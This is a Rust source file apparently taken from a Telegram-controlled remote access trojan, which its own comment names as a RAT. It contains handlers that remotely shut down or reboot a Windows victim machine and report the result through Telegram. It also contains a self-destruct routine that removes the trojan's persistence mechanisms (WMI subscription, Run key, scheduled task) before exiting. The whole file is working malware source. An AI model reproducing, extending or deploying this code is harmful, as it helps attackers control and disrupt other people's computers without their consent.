use std::process::Command;
use reqwest::blocking::Client;
use crate::telegram::send_message;

pub fn shutdown(client: &Client) {
    let _ = Command::new("shutdown").args(["/s", "/t", "0"]).spawn();
    let _ = send_message(client, "<b>Shutdown</b>\n<pre>initiated</pre>");
}

pub fn reboot(client: &Client) {
    let _ = Command::new("shutdown").args(["/r", "/t", "0"]).spawn();
    let _ = send_message(client, "<b>Reboot</b>\n<pre>initiated</pre>");
}

// BUGFIX: now calls cleanup_all before exit — removes WMI subscription,
// Run key, scheduled task. previously RAT would survive reboot via pers.
pub fn kill(client: &Client) {
    let _ = send_message(client, "<b>Self-destruct</b>\n<pre>cleaning persistence...</pre>");
    crate::features::persist::cleanup_all();
    let _ = send_message(client, "<b>Self-destruct</b>\n<pre>done, exiting</pre>");
    std::process::exit(0);
}
